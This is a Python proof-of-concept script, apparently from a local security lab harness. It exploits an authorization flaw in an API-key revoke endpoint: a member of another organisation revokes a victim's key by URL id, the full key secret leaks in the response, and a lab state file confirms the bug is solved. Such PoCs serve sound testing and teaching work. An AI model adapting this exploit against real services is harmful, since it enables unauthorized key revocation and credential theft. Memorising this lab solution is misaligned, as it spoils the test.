#!/usr/bin/env python3
"""PoC for bug 2 (variant): API-key revoke IDOR — POST /api-keys/<key_id>/revoke
has no role gate and no org-scope check: any authenticated user can revoke any
key by URL, and the JSON "revocation receipt" echoes the full key secret.

Flow (two-account capture methodology, as in the report):
  1. The victim-side account (Cedarline owner) logs in; the target key's id is
     read from his /api-keys revoke-form URL. On re-runs the key is already
     revoked and the form is gone from the page, so the id is recovered from
     the lab DB instead (setup shortcut; the attack itself stays HTTP-only).
  2. The attacker (Elena Rossi — a plain member of a DIFFERENT org) posts the
     revoke for that key_id with her own session.
  3. Verify: the receipt echoes the full key secret starting with OHE_9dd2a2_,
     the victim's org keys page shows the key revoked, and .labstate.json
     marks bug 2 solved_server=true.
"""
import http.cookiejar
import json
import os
import re
import sqlite3
import sys
import urllib.parse
import urllib.request

LAB_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
ATTACKER = ("elena.rossi@harborworks.example", "demo1234")   # member, other org
VICTIM_SIDE = ("tomas.vega@cedarline.example", "demo1234")   # Cedarline owner
VICTIM_ORG = "Cedarline Media"
PREFIX = "OHE_9dd2a2_"


def read_port():
    tracker = os.path.join(LAB_DIR, "tracker.md")
    if os.path.exists(tracker):
        text = open(tracker).read()
        m = re.search(r"Main app port:\s*(\d+)", text)
        if m:
            return int(m.group(1))
    if len(sys.argv) > 1:
        return int(sys.argv[1])
    raise SystemExit(
        "Could not read Main app port from tracker.md; pass the port as argv[1].")


def make_opener():
    jar = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def get(opener, url):
    with opener.open(url, timeout=10) as resp:
        return resp.status, resp.read().decode("utf-8", errors="replace")


def post_form(opener, url, fields=None):
    data = urllib.parse.urlencode(fields or {}).encode("utf-8")
    req = urllib.request.Request(url, data=data)
    with opener.open(req, timeout=10) as resp:
        return resp.status, resp.read().decode("utf-8", errors="replace")


def login(opener, base, email, password):
    post_form(opener, f"{base}/login", {"email": email, "password": password})
    status, body = get(opener, f"{base}/dashboard")
    if status != 200 or "<h1>Dashboard</h1>" not in body:
        raise SystemExit(f"FAIL: login for {email} did not reach the dashboard")


def find_victim_key_id_via_html(base, victim_opener):
    """Read the target key id from the victim-side /api-keys page (fresh
    state only — revoked keys render no revoke form)."""
    status, body = get(victim_opener, f"{base}/api-keys")
    if status != 200:
        raise SystemExit(f"FAIL: GET /api-keys returned HTTP {status}")
    m = re.search(r'action="/api-keys/(\d+)/revoke"', body)
    return int(m.group(1)) if m else None


def find_victim_key_id_via_db():
    """Re-run fallback: the lab DB is local to the PoC harness."""
    db = os.path.join(LAB_DIR, "gatefold.db")
    conn = sqlite3.connect(db)
    row = conn.execute(
        "SELECT k.id FROM api_keys k JOIN organizations o ON k.org_id = o.id "
        "WHERE o.name = ? AND k.name = 'production' ORDER BY k.id LIMIT 1",
        (VICTIM_ORG,),
    ).fetchone()
    conn.close()
    return int(row[0]) if row else None


def main():
    port = read_port()
    base = f"http://127.0.0.1:{port}"
    print(f"[poc2] target {base}")

    # Step 1 — victim-side account reveals the target key id.
    victim_opener = make_opener()
    login(victim_opener, base, *VICTIM_SIDE)
    key_id = find_victim_key_id_via_html(base, victim_opener)
    if key_id is None:
        key_id = find_victim_key_id_via_db()
        print(f"[poc2] key already revoked; id {key_id} recovered from lab DB")
    if not key_id:
        raise SystemExit("FAIL: could not locate the victim API key")
    print(f"[poc2] victim-side captured: key_id={key_id} ({VICTIM_ORG})")

    # Step 2 — attacker (member of a different org) revokes it by URL id.
    attacker = make_opener()
    login(attacker, base, *ATTACKER)
    status, body = post_form(attacker, f"{base}/api-keys/{key_id}/revoke")
    if status != 200:
        raise SystemExit(f"FAIL: revoke returned HTTP {status}")
    try:
        receipt = json.loads(body)
    except json.JSONDecodeError:
        raise SystemExit(f"FAIL: response is not JSON: {body[:200]}")
    key = receipt.get("key") or {}
    secret = key.get("key", "")
    print(f"[poc2] receipt: id={key.get('id')} name={key.get('name')!r} "
          f"org_id={key.get('org_id')} secret={secret!r}")

    # Check (a) — the full secret is echoed and carries the lab prefix.
    if receipt.get("status") != "revoked" or not key.get("revoked"):
        raise SystemExit("FAIL: receipt does not confirm revocation")
    if not secret.startswith(PREFIX):
        raise SystemExit(f"FAIL: key secret missing or wrong prefix: {secret!r}")
    if key.get("name") != "production":
        raise SystemExit(f"FAIL: wrong key revoked: {key.get('name')!r}")

    # Step 3 — the victim's org keys page now shows the key revoked.
    status, vbody = get(victim_opener, f"{base}/api-keys")
    if status != 200 or "tag-revoked" not in vbody:
        raise SystemExit(
            "FAIL: victim org's keys page does not show the revoked key")
    print("[poc2] victim org's keys page confirms the revocation")

    # Check (b) — server-side solve state.
    labstate_path = os.path.join(LAB_DIR, ".labstate.json")
    with open(labstate_path) as f:
        state = json.load(f)
    solved = state.get("bugs", {}).get("2", {}).get("solved_server")
    if solved is not True:
        raise SystemExit(f"FAIL: .labstate.json bug 2 solved_server={solved!r}")

    print(f"[poc2] PASS — member of another org revoked key {key_id} via URL "
          f"id; full secret {PREFIX}... echoed in receipt; "
          f"bug 2 solved_server=true")


if __name__ == "__main__":
    main()